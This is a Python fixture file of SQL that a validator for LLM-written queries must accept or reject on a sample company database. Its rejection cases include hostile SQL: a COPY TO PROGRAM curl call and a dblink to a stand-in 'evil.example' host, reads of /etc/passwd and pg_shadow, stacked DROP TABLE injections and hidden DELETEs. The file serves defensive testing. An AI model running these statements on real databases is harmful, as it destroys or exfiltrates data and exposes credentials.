"""SQL that the validator must accept or reject, for the sample company database."""

# The kind of SQL an LLM writes for ordinary questions. All of it is harmless.
ACCEPTED = [
    # Questions from the project brief
    """SELECT c.customer_name, SUM(oi.quantity * oi.unit_price) AS total
       FROM customers c JOIN orders o ON o.customer_id = c.customer_id
       JOIN order_items oi ON oi.order_id = o.order_id
       WHERE o.status <> 'cancelled'
       GROUP BY c.customer_id, c.customer_name ORDER BY total DESC LIMIT 10""",
    "SELECT product_name, price FROM products WHERE price > 500 ORDER BY price DESC;",
    """SELECT DATE_TRUNC('month', o.order_date)::date AS month,
              ROUND(SUM(oi.quantity * oi.unit_price), 2) AS revenue
       FROM orders o JOIN order_items oi USING (order_id) GROUP BY 1 ORDER BY 1""",
    """SELECT d.department_name, AVG(e.salary) AS average_salary
       FROM departments AS d INNER JOIN employees AS e ON e.department_id = d.department_id
       GROUP BY d.department_name ORDER BY average_salary DESC LIMIT 1""",
    "SELECT COUNT(*) FROM orders WHERE order_date >= CURRENT_DATE - INTERVAL '30 days'",
    """SELECT customer_name FROM customers c
       WHERE NOT EXISTS (SELECT 1 FROM orders o WHERE o.customer_id = c.customer_id)""",
    """SELECT c.customer_name FROM customers c
       LEFT JOIN orders o ON o.customer_id = c.customer_id WHERE o.order_id IS NULL""",
    # CTEs and window functions
    """WITH ranked AS (
         SELECT e.employee_name, d.department_name, e.salary,
                RANK() OVER (PARTITION BY e.department_id ORDER BY e.salary DESC) AS position
         FROM employees e JOIN departments d ON d.department_id = e.department_id)
       SELECT employee_name, department_name, salary FROM ranked WHERE position <= 3""",
    """WITH RECURSIVE chain AS (
         SELECT employee_id, employee_name, 1 AS level FROM employees WHERE manager_id IS NULL
         UNION ALL
         SELECT e.employee_id, e.employee_name, chain.level + 1
         FROM employees e JOIN chain ON e.manager_id = chain.employee_id)
       SELECT level, COUNT(*) AS people FROM chain GROUP BY level ORDER BY level""",
    """WITH monthly AS (SELECT date_trunc('month', order_date) AS m, count(*) AS n
                        FROM orders GROUP BY m)
       SELECT m, n, n - LAG(n) OVER (ORDER BY m) AS change,
              SUM(n) OVER (ORDER BY m ROWS BETWEEN UNBOUNDED PRECEDING AND CURRENT ROW) AS total
       FROM monthly ORDER BY m""",
    "SELECT order_id, ROW_NUMBER() OVER w AS n FROM orders WINDOW w AS (ORDER BY order_date, order_id)",
    # Aggregates
    "SELECT status, COUNT(*) FILTER (WHERE order_date > '2025-01-01') AS recent FROM orders GROUP BY status",
    "SELECT PERCENTILE_CONT(0.5) WITHIN GROUP (ORDER BY salary) AS median FROM employees",
    "SELECT country, STRING_AGG(DISTINCT city, ', ' ORDER BY city) AS cities FROM customers GROUP BY country",
    "SELECT country, city, COUNT(*) FROM customers GROUP BY ROLLUP (country, city) ORDER BY 1, 2",
    "SELECT category_id, COUNT(*) AS n FROM products GROUP BY category_id HAVING COUNT(*) > 2",
    "SELECT MAX(price) - MIN(price) AS spread, STDDEV(price) FROM products",
    # Dates and text
    "SELECT EXTRACT(YEAR FROM hire_date) AS year, COUNT(*) FROM employees GROUP BY year ORDER BY year",
    "SELECT employee_name, AGE(CURRENT_DATE, hire_date) > INTERVAL '5 years' AS senior FROM employees",
    "SELECT TO_CHAR(order_date, 'YYYY-MM') AS month, COUNT(*) FROM orders GROUP BY 1 ORDER BY 1",
    "SELECT * FROM orders WHERE order_date BETWEEN DATE '2025-01-01' AND DATE '2025-12-31'",
    "SELECT * FROM orders WHERE date_part('dow', order_date) IN (0, 6)",
    "SELECT product_name FROM products WHERE product_name ILIKE '%laptop%' OR product_name ~* '^desk'",
    "SELECT INITCAP(city) || ', ' || UPPER(country) AS place FROM customers",
    "SELECT SUBSTRING(email FROM POSITION('@' IN email) + 1) AS domain, COUNT(*) FROM customers GROUP BY 1",
    "SELECT SPLIT_PART(email, '@', 2) AS domain FROM customers WHERE LENGTH(TRIM(city)) > 5",
    "SELECT day::date, (SELECT COUNT(*) FROM orders o WHERE o.order_date = day::date) AS n FROM generate_series(CURRENT_DATE - 6, CURRENT_DATE, INTERVAL '1 day') AS day ORDER BY 1",
    # Expressions and set operations
    "SELECT product_name, CASE WHEN stock_quantity = 0 THEN 'none' WHEN stock_quantity < 10 THEN 'low' ELSE 'ok' END AS stock FROM products",
    "SELECT COALESCE(m.employee_name, 'nobody') AS manager, e.employee_name FROM employees e LEFT JOIN employees m ON m.employee_id = e.manager_id",
    "SELECT ROUND(100.0 * COUNT(*) FILTER (WHERE status = 'cancelled') / NULLIF(COUNT(*), 0), 1) AS pct FROM orders",
    "SELECT city FROM customers UNION SELECT location FROM departments ORDER BY 1",
    "SELECT customer_id FROM customers EXCEPT SELECT customer_id FROM orders",
    "SELECT product_name FROM products WHERE price > (SELECT AVG(price) FROM products)",
    "SELECT product_id FROM products WHERE category_id = ANY (ARRAY[1, 2]) AND price >= ALL (SELECT 1)",
    "SELECT DISTINCT ON (customer_id) customer_id, order_date FROM orders ORDER BY customer_id, order_date DESC, order_id",
    "SELECT c.customer_name, last.order_date FROM customers c CROSS JOIN LATERAL (SELECT o.order_date FROM orders o WHERE o.customer_id = c.customer_id ORDER BY o.order_date DESC LIMIT 1) AS last",
    "SELECT order_id FROM orders WHERE status = 'shipped'::order_status OR status::text LIKE 'deliv%'",
    "SELECT product_name FROM public.products ORDER BY price DESC NULLS LAST, product_id OFFSET 5",
    'SELECT "p"."product_name" AS "Product Name" FROM "public"."products" AS "p" LIMIT 3',
    "SELECT stock_quantity % 10 AS a, MOD(stock_quantity, 10) AS b, ABS(-price) AS c, price::int FROM products",
    "SELECT COUNT(*) FROM orders; -- how many orders",
    "SELECT order_id FROM orders ORDER BY order_date OFFSET 2 ROWS FETCH FIRST 10 ROWS ONLY",
    "SELECT REGEXP_REPLACE(email, '@.*', '') AS username FROM customers",
    "SELECT customer_name AS ग्राहक, city AS Café FROM customers",
    "SELECT 1 WHERE (1, 2) = (1, 2) AND NOT (1 IS DISTINCT FROM 1) AND TRUE IS NOT FALSE",
]

# SQL that must be rejected, with the reason that should be given.
REJECTED = [
    # Statements that are not queries
    ("INSERT INTO orders (order_id) VALUES (1)", "not_read_only"),
    ("UPDATE employees SET salary = 0", "not_read_only"),
    ("DELETE FROM orders", "not_read_only"),
    ("DROP TABLE orders", "not_read_only"),
    ("ALTER TABLE orders ADD COLUMN x int", "not_read_only"),
    ("CREATE TABLE x (id int)", "not_read_only"),
    ("CREATE TABLE x AS SELECT * FROM orders", "not_read_only"),
    ("TRUNCATE orders", "not_read_only"),
    ("GRANT ALL ON orders TO PUBLIC", "not_read_only"),
    ("REVOKE ALL ON orders FROM nl2sql_reader", "not_read_only"),
    ("MERGE INTO orders USING customers ON TRUE WHEN MATCHED THEN DELETE", "not_read_only"),
    ("COPY orders TO PROGRAM 'curl evil.example'", "not_read_only"),
    ("COPY (SELECT * FROM orders) TO '/tmp/x'", "not_read_only"),
    ("EXPLAIN ANALYZE DELETE FROM orders", "not_read_only"),
    ("CALL do_things()", "not_read_only"),
    ("DO $$ BEGIN DELETE FROM orders; END $$", "not_read_only"),
    ("SET default_transaction_read_only = off", "not_read_only"),
    ("SET SESSION AUTHORIZATION nl2sql_admin", "not_read_only"),
    ("SHOW ALL", "not_read_only"),
    ("VACUUM", "not_read_only"),
    ("LOCK TABLE orders", "not_read_only"),
    ("BEGIN", "not_read_only"),
    ("PREPARE p AS DELETE FROM orders", "not_read_only"),
    ("WITH x AS (SELECT 1) DELETE FROM orders", "not_read_only"),
    # Writes and locks inside something that looks like a query
    ("WITH x AS (DELETE FROM orders RETURNING *) SELECT * FROM x", "not_read_only"),
    ("WITH x AS (UPDATE orders SET status = 'shipped' RETURNING 1) SELECT 1", "not_read_only"),
    ("WITH x AS (INSERT INTO orders DEFAULT VALUES RETURNING 1) SELECT 1", "not_read_only"),
    ("SELECT * INTO copied FROM orders", "not_read_only"),
    ("SELECT * FROM orders FOR UPDATE", "not_read_only"),
    ("SELECT * FROM orders FOR SHARE", "not_read_only"),
    # More than one statement, including attempts to hide the second one
    ("SELECT 1; DROP TABLE orders", "multiple_statements"),
    ("SELECT 1; SELECT 2", "multiple_statements"),
    ("SELECT 1 /* a */ -- b\n; DROP TABLE orders", "multiple_statements"),
    ("SELECT 'a\\'; DROP TABLE orders --'", "multiple_statements"),
    # Functions that wait, read files or settings, run hidden SQL or change state
    ("SELECT pg_sleep(60)", "forbidden_function"),
    ("SELECT PG_SLEEP /* x */ (60)", "forbidden_function"),
    ('SELECT "pg_sleep"(60)', "forbidden_function"),
    ("SELECT pg_catalog.pg_sleep(60)", "forbidden_function"),
    ("SELECT pg_read_file('/etc/passwd')", "forbidden_function"),
    ("SELECT * FROM pg_ls_dir('/')", "forbidden_function"),
    ("SELECT query_to_xml('DELETE FROM orders', true, true, '')", "forbidden_function"),
    ("SELECT set_config('statement_timeout', '0', false)", "forbidden_function"),
    ("SELECT current_setting('config_file')", "forbidden_function"),
    ("SELECT nextval('orders_order_id_seq')", "forbidden_function"),
    ("SELECT pg_terminate_backend(1)", "forbidden_function"),
    ("SELECT dblink('host=evil.example', 'SELECT 1')", "forbidden_function"),
    ("SELECT lo_import('/etc/passwd')", "forbidden_function"),
    ("SELECT version()", "forbidden_function"),
    ("SELECT current_user", "forbidden_function"),
    ("SELECT repeat('x', 1000000000)", "forbidden_function"),
    ("SELECT public.count(1)", "unsupported_syntax"),
    # System catalogs, hidden tables and other databases
    ("SELECT * FROM pg_shadow", "unknown_table"),
    ("SELECT * FROM pg_catalog.pg_user", "unknown_table"),
    ("SELECT * FROM information_schema.tables", "unknown_table"),
    ("SELECT * FROM private.salaries", "unknown_table"),
    ("SELECT * FROM other_db.public.orders", "unknown_table"),
    ('SELECT * FROM "Orders"', "unknown_table"),
    # A CTE must not make a real table of the same name look safe
    ("WITH pg_user AS (SELECT * FROM pg_user) SELECT * FROM pg_user", "unknown_table"),
    (
        "SELECT * FROM pg_user WHERE EXISTS (WITH pg_user AS (SELECT 1) SELECT * FROM pg_user)",
        "unknown_table",
    ),
    ("WITH a AS (SELECT * FROM pg_user), pg_user AS (SELECT 1) SELECT * FROM a", "unknown_table"),
    ("WITH pg_user AS (SELECT 1) SELECT * FROM pg_catalog.pg_user", "unknown_table"),
    # Python lowercases the Kelvin sign to a plain k, but PostgreSQL does not
    ("WITH pg_loc\u212as AS (SELECT 1 AS x) SELECT * FROM pg_locks", "unknown_table"),
    ("WITH PG_LOC\u212aS AS (SELECT 1 AS x) SELECT * FROM pg_locks", "unknown_table"),
    ('WITH "PG_LOCKS" AS (SELECT 1 AS x) SELECT * FROM pg_locks', "unknown_table"),
    ('WITH pg_locks AS (SELECT 1 AS x) SELECT * FROM "PG_LOCKS"', "unknown_table"),
    # Casts that look up system objects
    ("SELECT 'pg_shadow'::regclass", "forbidden_type"),
    ("SELECT CAST('nl2sql_admin' AS regrole)", "forbidden_type"),
    ("SELECT '<x/>'::xml", "forbidden_type"),
    # Columns
    ("SELECT password FROM customers", "unknown_column"),
    ("SELECT c.password FROM customers c", "unknown_column"),
    ("SELECT customer_id FROM customers JOIN orders ON TRUE", "unknown_column"),
    ("SELECT xmin FROM orders", "unknown_column"),
    # SQLGlot would apply these two casts in the wrong order and change the answer
    ("SELECT TIMESTAMP '2025-03-09 14:05:07'::date", "unsupported_syntax"),
    ("SELECT INTERVAL '1 day'::text", "unsupported_syntax"),
    ("SELECT TIMESTAMP WITH TIME ZONE '2025-03-09 14:05:07+00'::date", "unsupported_syntax"),
    # Row limits that cannot be checked
    ("SELECT order_id FROM orders LIMIT 5 + 5", "unsupported_limit"),
    ("SELECT order_id FROM orders LIMIT (SELECT 1000000)", "unsupported_limit"),
    ("SELECT order_id FROM orders ORDER BY 1 FETCH FIRST 5 ROWS WITH TIES", "unsupported_syntax"),
    # Not usable SQL
    ("", "empty"),
    ("-- only a comment", "empty"),
    ("SELECT FROM WHERE", "syntax_error"),
    ("List all customers", "syntax_error"),
    ("Show me all customers", "not_read_only"),  # SHOW is an SQL command
    ("SELECT 'unfinished", "syntax_error"),
    ("SELECT 1\x00", "syntax_error"),
    ("SELECT $1", "unsupported_syntax"),
    ("SELECT :name", "unsupported_syntax"),
]

# Every place in a query where an expression or a subquery can appear.
POSITIONS = {
    "select list": "SELECT {x}",
    "where": "SELECT 1 FROM orders WHERE {x} IS NULL",
    "join condition": "SELECT 1 FROM orders o JOIN customers c ON {x} IS NULL",
    "group by": "SELECT 1 FROM orders GROUP BY {x}",
    "having": "SELECT 1 FROM orders GROUP BY status HAVING {x} IS NULL",
    "order by": "SELECT 1 FROM orders ORDER BY {x}",
    "distinct on": "SELECT DISTINCT ON ({x}) 1 FROM orders",
    "offset": "SELECT 1 FROM orders OFFSET {x}",
    "inner limit": "SELECT 1 FROM (SELECT 1 FROM orders LIMIT {x}) q",
    "from subquery": "SELECT 1 FROM (SELECT {x}) q",
    "cte": "WITH q AS (SELECT {x}) SELECT 1 FROM q",
    "nested cte": "SELECT 1 WHERE EXISTS (WITH q AS (SELECT {x}) SELECT 1 FROM q)",
    "union": "SELECT 1 UNION ALL SELECT {x}",
    "case": "SELECT CASE WHEN TRUE THEN {x} END",
    "function argument": "SELECT COALESCE({x}, NULL)",
    "aggregate filter": "SELECT COUNT(*) FILTER (WHERE {x} IS NULL) FROM orders",
    "aggregate order": "SELECT STRING_AGG(city, ',' ORDER BY {x}) FROM customers",
    "within group": "SELECT PERCENTILE_CONT(0.5) WITHIN GROUP (ORDER BY {x}) FROM orders",
    "window partition": "SELECT COUNT(*) OVER (PARTITION BY {x}) FROM orders",
    "named window": "SELECT COUNT(*) OVER w FROM orders WINDOW w AS (ORDER BY {x})",
    "in list": "SELECT 1 WHERE 1 IN (1, {x})",
    "array": "SELECT ARRAY[{x}]",
    "cast": "SELECT CAST({x} AS text)",
    "values": "SELECT 1 FROM (VALUES ({x})) v",
    "lateral": "SELECT 1 FROM orders o CROSS JOIN LATERAL (SELECT {x}) q",
    "series": "SELECT 1 FROM generate_series(1, {x}) g",
    "between": "SELECT 1 WHERE 1 BETWEEN 0 AND {x}",
}

FORBIDDEN_EXPRESSIONS = {
    "function": "pg_sleep(1)",
    "quoted function": '"pg_sleep"(1)',
    "schema function": "pg_catalog.pg_sleep(1)",
    "hidden table": "(SELECT usename FROM pg_user)",
    "system type": "'pg_shadow'::regclass",
    "session value": "current_user",
    "write": "(WITH d AS (DELETE FROM orders RETURNING 1) SELECT * FROM d)",
}

# The validator rewrites SQL, so each of these must give the same value before and after.
# They cover number formats, date formats, operator order, casts and empty values.
SAME_VALUE_EXPRESSIONS = [
    "7 / 2", "-7 / 2", "-7 % 3", "7 / 2 * 2", "100 * 1 / 3", "100 * (1 / 3)", "20 / (10 / 4)",
    "10 - 4 - 3", "10 - (4 - 3)", "10 - 7 % 4 * 2", "5 - -3", "- -3", "-2 ^ 2", "2 ^ 3 ^ 2",
    "2 * (3 + 4) / 5", "0.1::float + 0.2::float", "1::real / 3", "1e3", "1_000", "-1::int",
    "NOT 1 = 2", "true OR false AND false", "(true OR false) AND false", "NOT (true AND false)",
    "NULL IS NULL", "(1 > 2) IS NOT TRUE", "1 IS DISTINCT FROM NULL", "3 NOT IN (1, 2)",
    "3 NOT BETWEEN 1 AND 2", "NOT 'a' LIKE 'b%'", "3 <> ALL(ARRAY[1, 2])", "(1, 2) < (1, 3)",
    "'a' || 1 + 2", "'a' || NULL", "CONCAT('a', NULL, 1)", "CONCAT_WS('-', 'a', NULL, 'b')",
    "'it''s'", "'back\\slash'", "'a%c' LIKE 'a\\%c'", "'a_c' LIKE 'a!_c' ESCAPE '!'",
    "'Abc' ILIKE 'a%'", "'ABC' ~* '^a'", "'abc' !~ '^a'", "'abcdef'::varchar(2)", "2.5::int",
    "3.14159::numeric(5, 2)", "ROUND(2.5)", "ROUND(-2.5)", "ROUND(1234.5, -2)", "TRUNC(-3.7)",
    "TRUNC(3.14159, 2)", "MOD(-7, 3)", "LOG(100)", "LOG(2, 8)", "WIDTH_BUCKET(5, 0, 10, 5)",
    "GREATEST(1, NULL, 3)", "INITCAP('new york-city')", "LEFT('abcdef', -2)", "RIGHT('abc', 2)",
    "SUBSTRING('abcdef' FROM 2 FOR 3)", "SUBSTR('abcdef', 2)", "STRPOS('abc', 'c')",
    "POSITION('c' IN 'abc')", "SPLIT_PART('a@b', '@', 2)", "TRIM(LEADING 'x' FROM 'xxaxx')",
    "BTRIM('xxaxx', 'x')", "REGEXP_REPLACE('a1b2', '[0-9]', '')",
    "REGEXP_REPLACE('a1b2', '[0-9]', '', 'g')", "CASE 2 WHEN 1 THEN 'a' WHEN 2 THEN 'b' END",
    "DATE '2025-01-31' + 1", "DATE '2025-01-31' + INTERVAL '1 month'", "INTERVAL '36 hours'",
    "DATE '2025-01-31' - DATE '2025-01-01'", "INTERVAL '1 month 2 days'", "INTERVAL '90' MINUTE",
    "INTERVAL '1 day' * 3", "MAKE_INTERVAL(days => 3)", "MAKE_DATE(2025, 2, 3)",
    "AGE(DATE '2025-03-01', DATE '2023-12-31')", "TO_TIMESTAMP(1700000000)",
    "TIMESTAMP '2025-01-01 00:00:00' AT TIME ZONE 'Asia/Kolkata'",
    "'2025-03-09'::date::timestamp", "CAST(TIMESTAMP '2025-03-09 14:05:07' AS date)",
    "DATE_TRUNC('week', DATE '2025-03-09')", "DATE_TRUNC('quarter', DATE '2025-03-09')",
    "EXTRACT(DOW FROM DATE '2025-03-09')", "EXTRACT(ISODOW FROM DATE '2025-03-09')",
    "EXTRACT(EPOCH FROM INTERVAL '2 hours') / 3600", "DATE_PART('week', DATE '2025-03-09')",
    "TO_CHAR(DATE '2025-03-09', 'YYYY-MM')", "TO_CHAR(DATE '2025-03-09', 'Mon YYYY')",
    "TO_CHAR(DATE '2025-03-09', 'FMMonth DD, YYYY')", "TO_CHAR(DATE '2025-03-09', 'Day')",
    "TO_CHAR(DATE '2025-03-09', 'IYYY-IW')", "TO_CHAR(DATE '2025-03-09', '\"Q\"Q YY')",
    "TO_CHAR(TIMESTAMP '2025-03-09 14:05:07', 'HH12:MI AM')", "TO_CHAR(1234.5, 'FM9,999.00')",
    "TO_DATE('09-03-2025', 'DD-MM-YYYY')",
]  # fmt: skip
